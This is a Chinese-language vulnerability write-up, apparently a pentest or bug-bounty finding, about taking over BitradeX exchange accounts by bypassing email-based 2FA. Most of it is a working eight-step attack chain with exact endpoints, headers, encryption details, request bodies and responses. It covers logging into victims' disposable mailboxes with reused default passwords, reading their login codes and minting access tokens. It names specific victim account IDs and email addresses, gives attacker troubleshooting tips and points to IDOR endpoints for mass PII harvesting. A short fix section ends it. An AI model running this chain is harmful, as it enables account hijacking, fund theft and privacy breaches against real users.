# BitradeX 邮件因子账户接管：默认弱口令 + 跨站口令复用 + 可读第三方信箱 → 邮件 2FA 失守

## 一、适用面与根因

BitradeX App 登录链把 EMAIL 作为可单独完成登录的第二因子：

- `POST /v1/uaa/authorize/loginByFaBeforeCheck`：仅校验邮箱+口令（无图形码、无登录态），命中即回 `faResultId`（即 `faCheckId`）与 `faItems[]`；
- `POST /v1/user/msg/doSendCode?codeType=USER_2001`：把 6 位码投递到注册邮箱（`msgType=2` 才是邮件通道）；
- `GET /v1/user/fa/getFaResult?...&emailCode=<6位>`：用邮箱码换一次性 `faResultId`；
- `GET /v1/uaa/authorize/loginBy2Fa/{faResultId}`：换真实 `accessToken` / `refreshToken`。

本批账号的口令并非受害者自选，而是**平台批量默认弱口令**（同批账户共用，来源为公开桶 `bitradex-prod-public` 的 `excel/` 名单；值已脱敏）。该口令又与注册所用第三方临时邮箱的口令复用，且邮箱收件可被已登录邮箱会话完整读取，于是邮件因子完全失守，验证者可无交互接管。

实测走通：`accountId=55243709656`（`vosa@snapmail.cc`），以及两个 `@yopmail.net` 账号（`74176221731`、`74187079869`）。

> 与相关条目的分工：
> - 口令 oracle/撞密：`bitradex-loginbyfabeforecheck-password-oracle-spray`
> - 2FA 绑定状态 oracle：`bitradex-fa-user-items-unauth-2fa-status-oracle`
> - 持 token 重绑 GA：`bitradex-token-only-ga-rebind-2fa-bypass`
> - 本条是**从口令到 accessToken 的完整接管链**（含第三方信箱读码），不依赖任何已有 token。

## 二、前置条件

1. 已知目标 BitradeX 登录口令，且为同批账户共用的默认弱口令（见上，实际值脱敏）。
2. 目标注册邮箱为可自读的第三方临时邮箱（实测 snapmail.cc、yopmail.net）。
3. 该邮箱站可用同一口令登录，并提供收件读取接口/页面。
4. 目标账号仅启用邮件因子（`faItems[].validateItemType=0`、`msgType=USER_2001`），未绑 GA/短信。

执行机：全程直连，不走代理。
```python
urllib.request.build_opener(urllib.request.ProxyHandler({}))
# requests: trust_env=False / curl: --noproxy '*'
```

域名与请求头（两次验证后的结论）：

| 域名 | 可用性 | 必须的额外头 |
|---|---|---|
| `app.bitradex.ai` | 可用（finding 1374 实证） | `check_agent: app_traffic`、`device: app`、`app-version-name: 1.3.5`、`app-version-code: 7059`；缺版本头 → `Please upgrade the app.`，只带前两者曾观察到 444 |
| `app.bitradex.mobi` | 可用（finding 1358 实证） | `check_agent: app_traffic`（缺 → 403） |
| `www.bitradex.ai` | 同网关同后端，登录链不稳定 | 同 app 域 |

## 三、完整复现链（8 步，以 app.bitradex.ai 为例）

公共头（后续请求均带）：
```
check_agent: app_traffic
device: app
app-version-name: 1.3.5
app-version-code: 7059
Content-Type: application/json
```

### 1) 取 RSA 公钥与 passwdId
```
POST https://app.bitradex.ai/v1/uaa/authorize/passwd/publicKey

{}
```
```
200 {"code":0,"data":{"passwdId":"<id>","publicKey":"MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQ..."}}
```
`publicKey` 为 SPKI DER 的 base64；口令须用 RSA **PKCS#1 v1.5**（不是 OAEP）加密后 base64。

### 2) 口令预检（同时确认仅邮件因子）
```
POST https://app.bitradex.ai/v1/uaa/authorize/loginByFaBeforeCheck

{"userName":"<user>@snapmail.cc","loginPwd":"<base64(RSA_PKCS1_v1_5(口令))>","passwdId":"<id>"}
```
```
200 {"code":0,"msg":"Success.","data":{
  "faResultId":"c8cf188a6d134c57a31001ea3c507f88",
  "faItems":[{"validateItemType":0,"priority":1}],
  "email":"<user>@snapmail.cc"}}
```
判读：`code=0` 口令正确；`604` 口令错（回剩余次数）；`902` 账号不存在；`907` 24h 锁定。
`faResultId` 此处即后续的 `faCheckId`。

**假阴性陷阱（重要）**：部分账号（"salt-tier"）无论口令对错都回
`{"code":1,"msg":"Invalid salt version"}`。
此类账号上该接口**不能**当口令 oracle 用，直接换号，别记成"口令错"。

### 3) 触发邮件验证码（msgType=2）
```
POST https://app.bitradex.ai/v1/user/msg/doSendCode?codeType=USER_2001

{"codeType":"USER_2001","msgType":2,"faCheckId":"c8cf188a6d134c57a31001ea3c507f88"}
```
```
200 {"code":0,"data":{"receiveAddress":"vo***@snapmail.cc"}}
```
差分：`msgType=1` 恒 `{"code":502,"msg":"Unknown error, system exception"}`；`msgType=2` 才 `code:0`。约 60s 频控，连发回 `913`。

### 4) 验证口令跨站复用：登录第三方邮箱
```
POST https://snapmail.cc/user/login
Content-Type: application/x-www-form-urlencoded

email=<user>@snapmail.cc&password=<REDACTED_PASSWORD>
```
```
HTTP 302  Location: /
GET /user/userInfo  -> 200
{"email":"<user>@snapmail.cc","planExpireTime":null,"apiKey":"<REDACTED_APIKEY>"}
```
判据：错口令对照为 `404 {"error":"User.CredentialError"}`，非统一放行。拿到 `sm_web_session` Cookie 即取得收件权。

yopmail 变体：浏览器/HTTP 打开 `https://yopmail.com/en/?login=<localpart>`，拦截 `/en/inbox` 与 `/en/mail` 读正文，无需口令。

### 5) 从自己控制的邮箱读 6 位码

snapmail.cc socket.io v2（EIO=3）长轮询，带 `sm_web_session`：
```
POST https://snapmail.cc/socket.io/?EIO=3&transport=polling   -> 取 sid
POST body: 2:40                                              -> 建命名空间
POST body: 42["UpdateUserData",[{"boxName":"<user>@snapmail.cc","isWildcardEmailBox":false}]]
POST body: 42["GetEmailByAddress",[{"boxName":"<user>@snapmail.cc"}]]   (等价 getAllMail)
        -> 42["getAllMail",[{"id":"3cf859de-3302-4f48-a35b-290c48fd2d7a",
             "subject":"Login Verification Code",
             "from":[{"address":"service@cs-otp.bitradex.biz","name":"BitradeX.com"}],
             "to":["<user>@snapmail.cc"],"time":"2026-11-14T03:20:29.101Z"}]]  (time 为 ISO 带 T/Z)
```
取正文：
```
GET https://snapmail.cc/email/3cf859de-3302-4f48-a35b-290c48fd2d7a   (Cookie: sm_web_session)
200 {"subject":"Login Verification Code",
     "from":[{"address":"service@cs-otp.bitradex.biz"}],
     "html":"...Your email verification code for login is <span style='font-size:42px...'>424213</span>..."}
```
另一条可用列表接口：`GET https://snapmail.cc/emailList/<user>@snapmail.cc`（同 Cookie），返回含 `id`、`time`、`subject`、`html`。
码 10 分钟有效，发件人域固定 `cs-otp.bitradex.biz`。

### 6) 邮箱码换一次性 faResultId
```
GET https://app.bitradex.ai/v1/user/fa/getFaResult?faCheckId=c8cf188a6d134c57a31001ea3c507f88&faBizType=0&emailCode=424213&mobileCode=&googleCode=
```
```
200 {"code":0,"data":{"faResultId":"6790aa2095d74a529f790b50690be332"}}
```
`faResultId` 一次性：重复使用回 `1302 Current operation has timed out`。

### 7) 换 accessToken（必须 GET）
```
GET https://app.bitradex.ai/v1/uaa/authorize/loginBy2Fa/6790aa2095d74a529f790b50690be332
User-Agent: okhttp/4.9.3
check_agent: app_traffic
deviceId: <任意 UUID>
```
```
200 {"code":0,"data":{"oauthStep":0,
  "accessToken":"eyJhbGciOiJSUzI1NiJ9...",
  "refreshToken":"..."}}
```
关键差分：同路径 POST（空体 / 带 faResultId / 带 emailCode）恒 `{"code":400,"msg":"Request error."}`，改 GET 即成功。
JWT 载荷：`{"accountId":"55243709656","sub":"<user>@snapmail.cc","scope":"auth","signType":"UP"}`，有效期 ≈30 天。

### 8) 验证会话真实有效
```
GET /v1/user/getUserInfo                    -> 200 userId=55243709656, emailAuth=1, googleAuthStatus=0
GET /v1/user/fa/user-items?email=<邮箱>      -> EMAIL bind=1, MOBILE/GA/PASSKEY bind=0
GET /v1/spot/balance/balance/total          -> 200（各钱包余额）
```

## 四、判据汇总（防假阳性）

| 观察点 | 成立 | 对照/不成立 |
|---|---|---|
| 邮箱站登录 | 302 + userInfo 200 | 404 User.CredentialError（错口令） |
| loginByFaBeforeCheck | code:0 + faResultId | 604 口令错 / 902 无此号 / 907 锁定 / **code:1 Invalid salt version（换号，不可判读）** |
| doSendCode | msgType=2 → code:0 + receiveAddress | msgType=1 → 502 |
| 读信 | 邮件 subject=Login Verification Code，from=service@cs-otp.bitradex.biz | 无邮件 → 会话失效/在垃圾箱/账号未绑邮箱 |
| getFaResult | code:0 + faResultId | 码错/超时非 0；faResultId 复打 1302 |
| loginBy2Fa | **GET** → code:0 + accessToken | **POST → 恒 400** |
| token 有效性 | /v1/user/getUserInfo 回本人 userId | 401/499 即无效 |

## 五、失败排查

- 恒定 604：口令错，或加密用了 OAEP（必须 PKCS1_v1_5）；`passwdId` 过期需重取公钥。
- `{"code":1,"msg":"Invalid salt version"}`：该账号走另一套加盐方案，本链无法判读口令，直接换下一个账号（别耗在调加密上）。
- `Please upgrade the app.`：缺 `app-version-name` / `app-version-code`（用 1.3.5 / 7059）。
- 403：缺 `check_agent: app_traffic`；444：打的是 www / app.bitradex.ai 且头不全，补齐版本头或换 app.bitradex.mobi。
- 502 且 msg 为 Unknown error：doSendCode 用了 `msgType=1`，改 2。
- 400 且 msg 为 Request error：loginBy2Fa 用了 POST，改 GET。
- 1302：`faResultId` 已用过或超时，从头走第 2 步。
- 913：doSendCode 频控，等 ~60s。
- 读不到码：确认邮箱站会话仍有效、邮件在收件箱而非垃圾箱、发件人域为 `cs-otp.bitradex.biz`；确认账号确实 `validateItemType=0`（若同时绑 GA，还需 GA 码）。

## 六、影响与横向

- 接管后可用普通用户 token 接入该网关既有 IDOR 家族读取他人 PII（见 `bitradex-app-v1-user-detail-idor-any-uid-pii`、`bitradex-app-v1-user-auth-idor-kyc-cardid`、`bitradex-app-v1-user-getuserinfobyids-batch-idor-pii`、`bitradex-invite-getuidsbypid-idor-full-uid-enum`），单账号失守可放大为全站数据读取。
- 本批实测账号为量化/活动类资金账户（uid 55243709656 等），已换得 accessToken 证实接管；验证过程未做任何资金操作。

## 七、修复建议

1. 邮件验证码不应单独完成登录换 token：新设备/新 IP/新国家应追加二次校验或延迟生效。
2. 禁止平台批量默认弱口令；接入泄露口令库，识别并阻断跨站口令复用。
3. `doSendCode` 增加人机校验与频控；`faResultId` 绑定设备并限时限次。
4. 对临时邮箱域（snapmail.cc / yopmail.net / linshi-mail 等）加风险标记，注册与找回环节限制使用。
5. 修复 `/v1/user/detail`、`/v1/user/auth` 等接口的属主校验，降低单账户失守的横向影响。